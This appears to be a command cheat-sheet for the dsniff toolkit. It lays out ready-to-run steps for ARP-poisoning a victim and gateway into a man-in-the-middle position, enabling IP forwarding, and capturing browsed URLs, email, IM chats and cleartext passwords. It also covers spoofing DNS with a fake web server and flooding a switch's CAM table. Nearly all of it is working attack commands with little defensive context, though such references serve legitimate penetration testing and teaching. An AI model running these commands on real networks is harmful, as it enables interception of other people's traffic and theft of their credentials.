# Introduction
+ dsniff is a collection of small, focused tools for network auditing and credential-capture sniffing.
+ It includes ARP poisoning (`arpspoof`), credential capture (`dsniff`, `mailsnarf`, `msgsnarf`), and web/DNS tricks.
+ Each tool is standalone — chain them: poison with `arpspoof`, then sniff with the rest.
+ Written by Dug Song; the classic MITM toolkit that has appeared in countless old-school pentest talks.

# Commands
1. **ARP-poison a victim to route through you (run against the gateway too, in a second terminal):**
```bash
$ sudo arpspoof -i eth0 -t 192.168.1.50 192.168.1.1
```
+ Run a second instance reversed: `arpspoof -i eth0 -t 192.168.1.1 192.168.1.50` for full bidirectional MITM.
+ Enable IP forwarding so traffic keeps flowing: `sudo sysctl -w net.ipv4.ip_forward=1`.

2. **Sniff URLs browsed by every host on the wire:**
```bash
$ sudo urlsnarf -i eth0
```
+ Output is CLF (common log format) — pipe to `grep`, `awk`, or a file easily.

3. **Sniff email credentials and messages (POP/IMAP/SMTP):**
```bash
$ sudo mailsnarf -i eth0
```

4. **Sniff IM chats (AIM, ICQ, IRC, MSN) and passwords in clear text:**
```bash
$ sudo msgsnarf -i eth0
$ sudo dsniff -i eth0
```
+ `dsniff` itself picks up FTP, Telnet, HTTP basic auth, SNMP and friends.

5. **Fake a web server + spoof DNS to force victims through your MITM:**
```bash
$ sudo webmitm
$ sudo dnsspoof -i eth0 -f hosts.txt
```
+ hosts.txt format: `192.168.1.10 www.example.com` — pair these two for classic web MITM.

6. **Flood the switch CAM table to force it into hub mode (fail-open sniffing):**
```bash
$ sudo macof -i eth0
```
+ Also handy for stress-testing switches, not just sniffing. `-i IFACE` binds each tool to a NIC; `filesnarf -i eth0` (NFS recovery) rounds out the suite.

## Notes
+ Install on Kali: `apt install dsniff` — brings the whole arpspoof/urlsnarf/mailsnarf family.
+ Arch: `pacman -S dsniff` (or `yay -S dsniff-git`).
+ You need IP forwarding ON for arpspoof to be a transparent MITM, otherwise you DoS the victim.
+ Modern HTTPS tunnels straight past these tools — they shine on legacy/plaintext protocols.
